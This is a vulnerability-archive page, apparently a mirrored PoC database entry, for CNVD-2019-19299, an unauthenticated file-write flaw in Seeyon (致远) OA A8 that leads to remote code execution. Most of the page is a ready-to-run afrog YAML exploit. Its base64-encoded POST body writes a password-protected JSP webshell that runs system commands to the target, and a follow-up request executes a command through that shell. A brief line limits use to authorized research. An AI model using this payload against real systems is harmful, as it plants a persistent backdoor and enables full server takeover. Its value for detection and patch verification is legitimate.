---
title: 'CNVD-2019-19299: 致远OA A8 htmlofficeservlet Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: 致远OA A8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2019/CNVD-2019-19299.yaml
biupoc_url: https://poc.biu.life/ti/_jM2ps5rFjhYBq8isaLotrTGQwAPTUvhtq-xypeOVIVKZeAdlrLSNMqcqAenWqrkXsSBhVjeRJ5r8W6wrGcubQqLRAu7AKxSGK7OPOAHt9y_OBfCd-kAcmg8PC8
references:
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://github.com/sectestt/CNVD-2019-19299
- https://www.cnblogs.com/jijm123/p/15571458.html
- https://stack.chaitin.com/vuldb/detail/8e546b83-5028-41d6-b6dc-05cfef051b18
- https://www.secrss.com/articles/11709
- https://qkl.seebug.org/vuldb/ssvid-98012
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20htmlofficeservlet%20RCE%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4494.html
---

# CNVD-2019-19299: 致远OA A8 htmlofficeservlet Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_jM2ps5rFjhYBq8isaLotrTGQwAPTUvhtq-xypeOVIVKZeAdlrLSNMqcqAenWqrkXsSBhVjeRJ5r8W6wrGcubQqLRAu7AKxSGK7OPOAHt9y_OBfCd-kAcmg8PC8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致远OA A8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

远程攻击者在无需登录的情况下可通过向 URL /seeyon/htmlofficeservlet POST 精心构造的数据即可向目标服务器写入任意文件，写入成功后可执行任意系统命令进而控制目标服务器title="致远A8-V5协同管理软件 V6.1sp1"

## PoC

```yaml
id: CNVD-2019-19299

info:
  name: 致远OA A8 htmlofficeservlet Remote Code Execution
  author: zan8in
  severity: critical
  verified: false
  description: |
    远程攻击者在无需登录的情况下可通过向 URL /seeyon/htmlofficeservlet POST 精心构造的数据即可向目标服务器写入任意文件，写入成功后可执行任意系统命令进而控制目标服务器
    title="致远A8-V5协同管理软件 V6.1sp1"
  reference:
    - https://www.cxyzjd.com/article/guangying177/110177339
    - https://github.com/sectestt/CNVD-2019-19299
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20htmlofficeservlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
  tags: cnvd,cnvd2019,seeyon,oa,rce
  created: 2020/09/11

set:
  bodystr: base64Decode("REJTVEVQIFYzLjAgICAgIDM1NSAgICAgICAgICAgICAwICAgICAgICAgICAgICAgNjY2ICAgICAgICAgICAgIERCU1RFUD1PS01MbEtsVg0KT1BUSU9OPVMzV1lPU1dMQlNHcg0KY3VycmVudFVzZXJJZD16VUNUd2lnc3ppQ0FQTGVzdzRnc3c0b0V3VjY2DQpDUkVBVEVEQVRFPXdVZ2hQQjNzekIzWHdnNjYNClJFQ09SRElEPXFMU0d3NFNYekxlR3c0VjN3VXczelVvWHdpZDYNCm9yaWdpbmFsRmlsZUlkPXdWNjYNCm9yaWdpbmFsQ3JlYXRlRGF0ZT13VWdoUEIzc3pCM1h3ZzY2DQpGSUxFTkFNRT1xZlRkcWZUZHFmVGRWYXhKZUFKUUJSbDNkRXhReVlPZE5BbGZlYXhzZEdoaXlZbFRjQVRkTjFsaU40S1h3aVZHemZUMmRFZzYNCm5lZWRSZWFkRmlsZT15UldaZEFTNg0Kb3JpZ2luYWxDcmVhdGVEYXRlPXdMU0dQNG9FekxLQXo0PWl6PTY2DQo8JUAgcGFnZSBsYW5ndWFnZT0iamF2YSIgaW1wb3J0PSJqYXZhLnV0aWwuKixqYXZhLmlvLioiIHBhZ2VFbmNvZGluZz0iVVRGLTgiJT48JSFwdWJsaWMgc3RhdGljIFN0cmluZyBleGN1dGVDbWQoU3RyaW5nIGMpIHtTdHJpbmdCdWlsZGVyIGxpbmUgPSBuZXcgU3RyaW5nQnVpbGRlcigpO3RyeSB7UHJvY2VzcyBwcm8gPSBSdW50aW1lLmdldFJ1bnRpbWUoKS5leGVjKGMpO0J1ZmZlcmVkUmVhZGVyIGJ1ZiA9IG5ldyBCdWZmZXJlZFJlYWRlcihuZXcgSW5wdXRTdHJlYW1SZWFkZXIocHJvLmdldElucHV0U3RyZWFtKCkpKTtTdHJpbmcgdGVtcCA9IG51bGw7d2hpbGUgKCh0ZW1wID0gYnVmLnJlYWRMaW5lKCkpICE9IG51bGwpIHtsaW5lLmFwcGVuZCh0ZW1wKyJcbiIpO31idWYuY2xvc2UoKTt9IGNhdGNoIChFeGNlcHRpb24gZSkge2xpbmUuYXBwZW5kKGUuZ2V0TWVzc2FnZSgpKTt9cmV0dXJuIGxpbmUudG9TdHJpbmcoKTt9ICU+PCVpZigiYXNhc2QzMzQ0NSIuZXF1YWxzKHJlcXVlc3QuZ2V0UGFyYW1ldGVyKCJwd2QiKSkmJiEiIi5lcXVhbHMocmVxdWVzdC5nZXRQYXJhbWV0ZXIoImNtZCIpKSl7b3V0LnByaW50bG4oIjxwcmU+IitleGN1dGVDbWQocmVxdWVzdC5nZXRQYXJhbWV0ZXIoImNtZCIpKSArICI8L3ByZT4iKTt9ZWxzZXtvdXQucHJpbnRsbigiOi0pIik7fSU+NmU0ZjA0NWQ0Yjg1MDZiZjQ5MmFkYTdlMzM5MGQ3Y2U=")
rules:
  r0:
    request:
      method: POST
      path: /seeyon/htmlofficeservlet
      body: "{{bodystr}}"
    expression: response.status == 200 && response.body.bcontains(b'DBSTEP V3.0') && response.body.bcontains(b'"asasd33445".equals(request.getParameter("pwd"))')
  r1:
    request:
      method: GET
      path: /seeyon/test123456.jsp?pwd=asasd3344&cmd=cmd%20+/c+echo+wangming
    expression: response.status == 200 && response.body.bcontains(b'wangming')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_cnvd-2019-19299-致远oa-a8-htmlofficeservlet-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2019-19299-致远oa-a8-htmlofficeservlet-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2019/CNVD-2019-19299.yaml
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://github.com/sectestt/CNVD-2019-19299
- https://www.cnblogs.com/jijm123/p/15571458.html
- https://stack.chaitin.com/vuldb/detail/8e546b83-5028-41d6-b6dc-05cfef051b18
- https://www.secrss.com/articles/11709
- https://qkl.seebug.org/vuldb/ssvid-98012
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20htmlofficeservlet%20RCE%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4494.html
